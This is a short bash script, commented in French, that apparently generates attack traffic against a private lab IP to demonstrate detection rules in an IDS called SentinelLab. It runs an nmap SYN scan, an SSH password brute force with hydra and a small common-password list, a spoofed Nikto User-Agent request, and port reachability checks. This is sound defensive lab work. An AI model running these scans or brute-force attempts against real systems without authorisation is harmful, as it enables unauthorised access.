#!/bin/bash
# SentinelLab - scénarios d'attaque pour la démonstration (labo uniquement !)
# Usage : bash attaque.sh [scan|ssh|web|test]
CIBLE=${CIBLE:-192.168.110.20}

case "$1" in
  scan)   # scan SYN des 1000 premiers ports -> règle « Scan de ports » (gravité 2)
    echo ">> Scan de ports vers $CIBLE"
    sudo nmap -sS -T4 -p 1-1000 "$CIBLE" ;;
  ssh)    # force brute SSH avec une petite liste -> règle « Force brute SSH » (gravité 1)
    echo ">> Force brute SSH vers $CIBLE (utilisateur admin)"
    printf "123456\npassword\nazerty\nadmin123\nqwerty\nletmein\nsoleil\ntunisie\niset2026\nroot\n" > /tmp/mots.txt
    hydra -l admin -P /tmp/mots.txt -t 4 -W 1 "ssh://$CIBLE" ;;
  web)    # requête avec le User-Agent du scanner Nikto -> gravité 3 (journalisée seulement)
    echo ">> Scanner web vers $CIBLE"
    curl -s -o /dev/null -w "HTTP %{http_code}\n" -A "Mozilla/5.00 (Nikto/2.5.0)" "http://$CIBLE/" ;;
  test)   # la cible me répond-elle encore ? (pour voir le blocage)
    echo ">> Test d'accès à $CIBLE"
    timeout 3 bash -c "echo > /dev/tcp/$CIBLE/80" && echo "Port 80 : JOIGNABLE" || echo "Port 80 : BLOQUÉ (pas de réponse)"
    timeout 3 bash -c "echo > /dev/tcp/$CIBLE/22" && echo "Port 22 : JOIGNABLE" || echo "Port 22 : BLOQUÉ (pas de réponse)" ;;
  *) echo "usage : bash $0 [scan|ssh|web|test]" ;;
esac
